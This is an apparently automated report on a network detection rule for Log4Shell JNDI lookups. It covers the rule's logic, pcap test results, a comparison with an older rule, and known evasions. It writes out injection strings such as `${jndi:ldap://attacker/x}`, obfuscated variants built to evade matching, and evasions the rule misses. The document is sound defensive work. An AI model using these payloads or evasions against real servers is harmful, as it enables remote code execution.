PARTIAL — rules/230.log4shell_jndi_lookup.xml
# Rule 230 — Log4Shell (CVE-2021-44228): PARTIAL

Detects a log4j JNDI lookup (`${jndi:ldap|ldaps|rmi|dns|iiop|http://...}`, URL-encoded or obfuscated with nested lookups) in any TCP payload; 74 of 74 in-scope attack traces alert (72 public + 1 repo + 1 crafted), 0 alerts on 5 benign pcaps. PARTIAL because (a) cyberlab was unavailable (no Docker daemon), so there is no lab capture and the crafted trace is labelled `crafted`, and (b) the rule uses a DPI WORKAROUND (raw TCP payload scan) for headers MMT-DPI does not extract.

## How the attack works and how the rule detects it
An attacker places a log4j lookup such as `${jndi:ldap://attacker/x}` in any request field the target application logs (URI, User-Agent, X-Api-Version, Authorization, body). A vulnerable log4j (2.0-beta9 to 2.14.1) resolves it, contacts the attacker's LDAP/RMI server and loads remote code. Obfuscations (`${::-j}`, `${lower:x}`, `${env:X:-}`, `%24%7B...`) defeat plain string matching. The rule is a single-packet `THEN` (delay 0). Event 1 calls `em_log4j_jndi(tcp.p_payload, tcp.payload_len)`: it %-decodes and lower-cases the payload, resolves `${...}` lookups innermost-first the way log4j does (`${lower:X}`/`${upper:X}` -> X, `${key:-default}` -> default), and requires `${jndi:<scheme>://`; it also decodes the base64 credentials of an `Authorization: Basic` header and scans them. Event 2 `(ip.src != ip.dst)` only adds the addresses to the alert.

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup

**Attack.** The attacker sends a request in which a field the server logs (URI query, User-Agent, X-Api-Version or another header, the body, or the user name inside `Authorization: Basic`) holds a Log4j lookup such as `${jndi:ldap://attacker/x}`. A vulnerable log4j-core (2.0-beta9 to 2.15.0) expands the lookup when it logs the string, connects to the attacker's LDAP or RMI server and loads and runs the class it returns. Attackers hide the word `jndi` with nested lookups that Log4j itself resolves (`${::-j}`, `${lower:J}`, `${env:X:-}`) and with percent-encoding, so a fixed string match misses them.

**Signal.** In the payload of a cleartext TCP segment on any port: the text `${jndi:` followed by a naming-service scheme and `://` (ldap, ldaps, rmi, dns, iiop, http, https, corba, nis, nds), after percent-decoding, lower-casing and resolving the obfuscating lookups the way Log4j does; the same test runs on the base64-decoded value of an `Authorization: Basic` header. It is distinctive because ordinary traffic has no reason to carry a JNDI lookup to a remote naming service, while template text such as `${user}`, `${env:HOME}`, `${::-x}` or the bare word "jndi" does not resolve to one (crafted benign flows: 0 alerts). The rule does not check direction: the attack travels client to server, but a server response that echoes the lookup would match too.

**Rule logic.** A single-packet ATTACK property, `THEN` with delay 0 ms. Event 1 is `#em_log4j_jndi(tcp.p_payload, tcp.payload_len) == 1`: the function skips payloads with neither `$` nor `%24`, copies the whole payload, decodes `%XX` once, lower-cases it and resolves `${...}` innermost-first with a stack of up to 32 levels (`${lower:X}`/`${upper:X}` become X, `${key:-default}` becomes default, `${jndi:...}` is kept), then looks for `${jndi:<scheme>://`. Whatever the `$` test gave, it also finds `Authorization: Basic ` (any case, one space), base64-decodes the value (standard and URL-safe alphabets) and scans it the same way. Event 2 `(ip.src != ip.dst)` only adds the addresses to the alert. The report lists the schemes as ldap/ldaps/rmi/dns/iiop/http; the rule also accepts https, corba, nis and nds.

**Look-alikes.** The scan is not limited to HTTP requests: any cleartext TCP payload that quotes a real lookup, such as a security page or a log forwarded in clear, alerts, and the alert does not say which header carried it. `${env:NAME:-x}` is always read as its default x, even when NAME exists. Five benign pcaps (repo HTTP, SQLi, Nikto and 10 crafted look-alike flows) gave 0 alerts.

**Evasions.** Missed (report): a lookup split across TCP segments (no reassembly), TLS/HTTPS, UDP carriers, double percent-encoding (`%2524`), base64 outside `Authorization: Basic`, and other Log4j functions used to build `jndi` (`${date:...}`, `${java:...}`). Nesting deeper than 32 levels is copied literally (not tested). All 72 public evasion pcaps (EV0–EV8 over URI, User-Agent, X-Api-Version, HTTP method token and Basic auth) alerted.

**Sources.**
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE record: JNDI lookups in logged text let an attacker who controls it load code from an LDAP or other JNDI server (Log4j 2.0-beta9 to 2.15.0).
- Detection: https://github.com/nhnghia/log4shell-pcaps — public pcaps of every carrier field and evasion form (table EV0–EV8) that a detector must catch; its README cites the FOX-SRT detection sids 21003733/21003735.

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code


## Checks
| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check http.uri http.user_agent http.method http.header http.x_api_version http.content_type` | 5/6 found; `http.x_api_version` missing | PASS (gap recorded) |
| DPI extracted | `probe_attrs.sh` on ldap-uri-params-ev0, ldap-user-agent-ev2, rmi-x-api-version-ev0, ldap-http-method-ev0, ldap-basic-auth-ev0 | `http.uri`, `http.user_agent` >0; `http.header` "not implemented"; no per-header attribute for X-Api-Version/Authorization; ldap-http-method JNDI request not classified as HTTP (only `tcp.p_payload` sees it) | WORKAROUND |
| Compile (-Werror) + lint | `test_rule.sh --rule rules/230.log4shell_jndi_lookup.xml --id 230 ...` | 230.so built, no warning, lint PASS | PASS |
| Runtime | same, `--valgrind` on last run (`test-final-valgrind.txt`) | exit 0 on every pcap, valgrind `--error-exitcode=99` clean (leak check off) | PASS |
| Detection | 72 public pcaps + repo pcap + crafted attack.pcap (`compare/new-230.txt`) | 74/74 pcaps alert; crafted 15 alerts for 15 flows | PASS (crafted part labelled `crafted`) |
| False positives | crafted benign.pcap (10 look-alike flows), `http_1flow_p30`, `http_mal`, `19.SQLI`, `15.nikto` | 0 alerts each | PASS (benign HTTP from repo + crafted) |
| Lab traces | cyberlab (`$CL/cyberlab doctor`) | Docker daemon not reachable | UNTESTED (unavailable) |
| Regression | `regression.sh` vs baseline | baseline 0 failing of 36; after add_check 0 failing of 37; one transient new failure (77.log4shel... — rule 230 alerts there too, true detection) registered | PASS |
| `check/` registration | `add_check.sh --id 230 --pcap check/lab/230.../out/attack.pcap --name 230.log4shell_jndi_lookup`; `add_check.sh --id 230 --pcap check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` | 15 lines / 1 line for rule 230 added, `make _check.* => OK` both | PASS |
| Existing-rule search | Step 2 + re-check (`grep -l tcp.p_payload rules/*.xml \| xargs grep -il jndi`) | 1 compared (rule 77), re-check found nothing new | — |
| External traces | `compare/new-230.txt` | 72 public + 1 repo, 0 misses | NOTE (none missed) |

Step 6 iterations: 2/5 (iteration 1: 18 `*-basic-auth-*` traces missed -> added base64 `Authorization: Basic` decoding; iteration 2: all pass, with `--valgrind`).

## Results per trace
| Trace | Kind | Provenance | Role | Expected | New rule 230 | Existing rule 77 |
|---|---|---|---|---|---|---|
| `check/lab/230.log4shell_jndi_lookup/out/attack.pcap` (= `check/pcap/230.log4shell_jndi_lookup.pcap`) | generated | crafted (`gen_crafted.py`), sha256 2215e72e8bbb | attack: plain/scheme/header/encoded/obfuscated/body, 15 flows | ≥1 | 15 | 0 |
| `check/lab/230.log4shell_jndi_lookup/out/benign.pcap` | generated | crafted, sha256 2e5edf470dc0 | benign: `${user}`, `${env:HOME}`, `${::-x}`, word "jndi", `ldap://` w/o lookup, form post | 0 | 0 | 0 |
| ldap-/rmi- `uri-params-ev0..8` (18 pcaps) | external | public, https://github.com/nhnghia/log4shell-pcaps (SHA-256 list in `ext/SHA256SUMS`) | attack (V1 URI, URL-encoded) | ≥1 each | 18/18 (1 each) | 14/18 (misses ldap ev1, ev6; rmi ev4, ev6) |
| ldap-/rmi- `user-agent-ev0..8` (18) | external | public, same repo | attack (V2 User-Agent) | ≥1 | 18/18 | 14/18 (misses ldap ev1, ev6; rmi ev4, ev6) |
| rmi- `x-api-version-ev0..8` (9) | external | public, same repo | attack (V3 other header) | ≥1 | 9/9 | 0/9 |
| ldap- `http-method-ev0..8` (9) | external | public, same repo | attack (payload in request-line method token) | ≥1 | 9/9 | 0/9 |
| ldap-/rmi- `basic-auth-ev0..8` (18) | external | public, same repo | attack (V4 base64 Authorization) | ≥1 | 18/18 | 0/18 |
| `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` | external | repo, sha256 a8e400806a3316d2c825 | attack (V1) | ≥1 | 1 | 1 |
| `check/pcap/http_1flow_p30.pcap` | external | repo, sha256 3d4b8ca89a3f | benign HTTP | 0 | 0 | 0 |
| `check/pcap/http_mal.pcap` | external | repo, sha256 1eb7ee5770200 | benign (malformed HTTP) | 0 | 0 | 0 |
| `check/pcap/19.SQLI.pcap`, `check/pcap/15.nikto.pcap` | external | repo, sha256 f100619863274 (SQLI) | benign w.r.t. this attack (other attacks, no JNDI) | 0 | 0 | 0 |

Totals (`compare/new-230.txt`, `compare/existing-77.txt`): new rule 74 pass / 0 fail on attack traces; rule 77 29 pass / 45 fail.

## Comparison with existing rules
- `rules/77.log4shell_attack.xml` (property 77; found in Step 2; description cites CVE-2021-44832 although the payloads are CVE-2021-44228): checks `http.uri` and `http.user_agent` after URL-decode/lower-case/space-strip against 16 fixed obfuscated strings; the plain `${jndi:ldap://` is not in the list. It misses ev1/ev6 (ldap) and ev4/ev6 (rmi) in URI and User-Agent, every other header (X-Api-Version), the HTTP-method variant, Basic auth, and the crafted plain/scheme/body cases. Rule 230 differs by (1) resolving lookups structurally instead of fixed strings, (2) scanning the whole TCP payload rather than two fields, (3) base64 Basic auth. Verdict: **new rule adds coverage**; rule 77 detects nothing that 230 misses on these traces. Rule 77 is not modified; both fire on its own pcap (registered in `check/expect/77...csv`, which now also holds rule 230's alert).
- Related, not compared: ET Open sid 2034647 and FOX-SRT sids 21003733/21003735 (indicator-level only; cited, not copied, not runnable here); rule 222 matched only the word "jndi" by grep (DICOM injection rule, unrelated).

## Artifacts
- Rule: `rules/230.log4shell_jndi_lookup.xml`
- Test: `check/pcap/230.log4shell_jndi_lookup.pcap`, `check/expect/230.log4shell_jndi_lookup.csv`; modified `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv` (adds rule 230's alert)
- Comparison runs: `$WORK/compare/` (`new-230.txt`, `existing-77.txt`)
- Lab: `check/lab/230.log4shell_jndi_lookup/` (`gen_crafted.py`, `out/attack.pcap`, `out/benign.pcap` — crafted, no cyberlab mission)
- DPI request: `docs/dpi-requests/230.log4shell_jndi_lookup.md` (grammar check of the draft: compile+lint PASS with `http.user_agent` substituted); issue NOT FILED (unattended run; `Issue: no`)
- PR: not opened (unattended; `PR: no`)

## Sources
- https://www.cve.org/CVERecord?id=CVE-2021-44228 (fetched by `fetch_intel.py`)
- https://github.com/nhnghia/log4shell-pcaps (public pcaps, README evasion table EV0–EV8), SHA-256 of each in the bundle's `ext-SHA256SUMS`
- Provenance: external = public (URL + SHA-256) or repo; the two lab pcaps are `crafted` (`check/lab/230.log4shell_jndi_lookup/gen_crafted.py`), never lab captures.

## Limits and assumptions
- cyberlab unavailable (Docker daemon not reachable): no lab capture; the crafted trace proves field/payload matching only. Window/rate/order/framing are not relevant to this single-packet rule, but framing on a real server was UNTESTED beyond the public captures.
- WORKAROUND: tcp.p_payload scan (accepted by the recorded default answer in `questions.md`). Misses a lookup split across TCP segments (no reassembly), TLS/HTTPS, UDP carriers, double URL-encoding, base64 outside `Authorization: Basic`, and other log4j functions (`${date:...}`, `${java:...}`, etc.) used to build `jndi`. It also fires on responses or any TCP payload that contains such a string (e.g. security documentation); it does not say which header carried it.
- Only `${key:-default}` with a non-`jndi` key is resolved to the default (assumes the key is unset, e.g. `env:NaN`); `${env:HOME:-j}` style strings that resolve to a real value are treated as the default.
- `ASSUMED`: ID 230 from `next_rule_id.sh --series 230`; intent ATTACK; per-request threshold-free detection.
- Mild runtime cost: every TCP packet with a `$` or `%24` is copied and scanned; `Authorization: Basic` search runs on each TCP payload.
- No Windows/macOS container run; binaries were the checkout's prebuilt ones (sanity check PASS).

## Decision
Review and merge rule 230 (no PR opened; the run is unattended). Decide whether to keep rule 77: rule 230 detects every trace rule 77 detects plus 45 more, so 77 is a duplicate for this attack. Review `docs/dpi-requests/230.log4shell_jndi_lookup.md` and file it with mmt-dpi if you want per-header extraction (not filed). To upgrade to COMPLETE: provide Docker for a cyberlab lab capture.

## Archive
Bundle: /out/work/examples/2026-11-25-log4shell-jndi-lookup (default dest = $WORK because the invoke dir is the checkout). No `examples/README.md` Runs table exists, so no row was added.
